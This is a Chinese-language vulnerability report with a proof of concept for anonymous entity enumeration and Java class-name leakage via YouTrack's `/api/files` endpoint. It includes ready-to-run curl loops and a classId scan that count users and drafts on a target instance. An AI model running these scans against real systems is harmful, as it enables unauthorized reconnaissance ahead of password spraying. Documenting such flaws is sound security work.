# YouTrack /api/files/{classId}-{localId}?sign= 匿名实体枚举 + 内部 Java 类名泄露

## 0. 结论速览

YouTrack 的 REST 文件端点 `/api/files/{classId}-{localId}?sign=<任意值>` 对匿名开放，
且内部实现是**先按 id 解析持久化实体、再校验/强转成 `XdPersistentFile`**：

* 实体存在、但不是文件类型 → 强转失败，**500 并把内部 Java 完整类名逐字写进 `error_description`**；
* 实体不存在 → **404** `{"error":"Not Found","error_description":"File with id <cid>-<lid> not found"}`；
* 实体是文件/附件类型 → **301** `Location: /issue/attachment`（0 字节，不返回内容）；
* 完全不带 `sign` → **400** `{"error":"Bad Request","error_description":"Sign parameter is required"}`。

500/404 的差异构成一个**匿名实体存在性 oracle**，可以在没有任何账号的前提下
数出实例里有多少用户、多少文章草稿、多少各类持久化实体，同时拿到内部包/类名做版本指纹。

**危害边界（别夸大）**：本次未取得任何文件字节。文件型实体（classId 133）无论 sign 为空、
md5/sha1/sha256/base64(id)、任意串，一律 301 到 SPA 路由，说明 `sign` 参数只判“是否存在”，
登录/共享草稿签名绑定语义未实证。所以这条的定性是 **info-expose / 内部信息泄露 + 实体枚举**，
不是任意文件读取。

## 1. 前置条件

1. 目标为 JetBrains YouTrack 自建实例（实测 2026.2.19766）；`/api/*` 匿名可达（未被强制跳登录）。
2. 零凭据：不需要账号、Cookie、Token、CSRF。
3. `sign` 查询参数必须**出现**，空值 `sign=` 同样被接受 —— 这本身就是缺陷点（参数门只做存在性判断）。
4. curl 必须 `--noproxy '*'` 直连；走系统代理/平台代理会出现 502、空体或头部改写，是最常见的假阴性/假阳性来源。
5. 只发只读 GET，别打写接口；`/api/files` 属高频日志路径，建议 1 发/s 以内。

## 2. 判型表（三态 + 参数门）

| 观测 | 含义 |
|---|---|
| `500` + `{"error":"server_error","error_description":"class <A> cannot be cast to class <B> (...)"}` | 实体存在，且类型不是 `XdPersistentFile` → **存在 + 类名泄露** |
| `404` + `{"error":"Not Found","error_description":"File with id <cid>-<lid> not found"}` | 该 localId 不存在 → **不存在** |
| `301` + `Location: /issue/attachment` + `Content-Length: 0` | 文件/附件型实体存在，被前端路由接管，**不返回字节** |
| `400` + `{"error":"Bad Request","error_description":"Sign parameter is required"}` | 漏了 `sign` 参数（说明参数门与实体解析是两段逻辑） |
| `401` / 302 到登录页 | 实例关闭了匿名访问，本条方法不适用 |

## 3. 复现步骤

```bash
H='https://<TARGET>'          # 换目标只改这一行
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ── 判据 1：匿名请求进入实体解析并泄露内部类名
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' "$H/api/files/1-1?sign=1"
# 期望：
# {"error":"server_error","error_description":"class jetbrains.youtrack.core.persistent.user.XdUser
#  cannot be cast to class jetbrains.youtrack.core.persistent.XdPersistentFile (...)"}
# [500]

# ── 判据 2：存在性 oracle（同 classId 递增 localId，找 404 断点）
for i in $(seq 1 20); do
  printf '%-8s ' "1-$i"
  curl -sS --noproxy '*' -A "$UA" -o /tmp/b.$i -w '%{http_code} ' "$H/api/files/1-$i?sign=1"
  head -c 140 /tmp/b.$i; echo
done
# 1-1..1-12 → 500（XdUser）  1-13 → 404  ⇒ 该实例恰有 12 个用户

# ── 判据 3：换 classId 定位其它实体类型 / 计数
curl -sS --noproxy '*' -A "$UA" "$H/api/files/181-1?sign=1"   # 500 → ...article.XdArticleDraft
curl -sS --noproxy '*' -A "$UA" "$H/api/files/181-6?sign=1"   # 404 → 草稿实体 1..5 共 5 个
curl -sS --noproxy '*' -A "$UA" "$H/api/files/451-1?sign=1"   # 500 → ...scripts.persistent.XdPluggedAttributeDeclaration
curl -sS --noproxy '*' -A "$UA" "$H/api/files/522-1?sign=1"   # 500 → "XdEntityType for type Question is not registered or defined. Consider to invoke XdModel.scanClasspath()"

# ── 判据 4：sign 只判存在（空值与任意串等价），且缺少即 400
curl -sS --noproxy '*' -A "$UA" -D - -o /dev/null "$H/api/files/133-1?sign="   # 301 Location: /issue/attachment
curl -sS --noproxy '*' -A "$UA" "$H/api/files/133-1"                          # 400 Sign parameter is required
curl -sS --noproxy '*' -A "$UA" "$H/api/files/133-999999999?sign=1"           # 404 边界反向对照
```

## 4. 类 ID → 实体类型（本次实测，仅作参考样例）

| classId | 回显类 | 现象 |
|---|---|---|
| 1 | `jetbrains.youtrack.core.persistent.user.XdUser` | 1-1..1-12 全 500，1-13 404 → 12 个用户 |
| 181 | `jetbrains.youtrack.core.persistent.article.XdArticleDraft` | 1..5 存在，6 404 → 5 篇草稿 |
| 451 | `jetbrains.youtrack.scripts.persistent.XdPluggedAttributeDeclaration` | 存在（插件属性声明） |
| 522 | `Question`（未注册实体类型） | 500 `XdEntityType ... is not registered` |
| 133 | 文件/附件型 | 301 → `/issue/attachment`，不返回字节 |

> classId 是实例内部的 entity type 编号，取决于该实例的模型初始化顺序，**不同实例不一定相同**。
> 不要硬编码：先用下面的扫描找到 500 回显，再按返回的类名归类。

## 5. classId 空间扫描（发现未知实体类型）

```bash
H='https://<TARGET>'; UA='Mozilla/5.0 ... Chrome/131 ...'
for c in $(seq 1 60); do
  code=$(curl -sS --noproxy '*' -A "$UA" -o /tmp/c.$c -w '%{http_code}' "$H/api/files/$c-1?sign=1")
  if [ "$code" = "500" ]; then
    echo "== classId $c"
    grep -oE 'class [a-zA-Z0-9_.$]+' /tmp/c.$c | head -2
  fi
  sleep 1
done
```

命中后对每个 classId 用判据 2 的循环二分/递增，得到该类型实体数量的下界。

## 6. 危害口径

* **可匿名枚举**：实例用户总数（精确到连续 localId 的上界）、文章草稿数、插件属性声明等内部元数据规模，
  对社工/口令喷洒前的“有多少真实账号”判断很有价值。
* **内部类名/包结构泄露**：`jetbrains.youtrack.*` 完整限定名逐字回显，可与版本指纹结合定位后续接口与已知问题面。
* **未取得的部分**：文件字节读不到（301 到 SPA）；`sign` 的签名绑定语义未验证（空值即通过说明校验极弱或未触发）。
  后续若有合法共享草稿/附件签名，值得单独复核“sign 是否真正绑定路径”。

## 7. 常见失败原因（假阴性排查）

1. **走了代理**：必须 `--noproxy '*'`；代理会把它变成 502/空体，或改掉 `error_description`。
2. **漏了 `sign`**：直接 GET `/api/files/1-1` 只会拿到 400，容易误判“接口不可用”。
3. **只看到 404 就放弃**：404 body 里明确写着 `File with id ... not found`，这恰恰证明接口在工作。
4. **把 301 当成功**：301 是前端路由接管，没有字节；据此宣称任意文件读取是错的。
5. **classId 硬编码**：换实例后 classId 布局变化，先用第 5 节扫描定位。
6. **实例禁止匿名**：`/api/*` 返回 401/302 时本条方法不成立，先做匿名可达性基线。
7. **限速/告警**：连续扫 localId 会产生大量 500，生产环境务必降速（≥1s/发）并只取必要区间。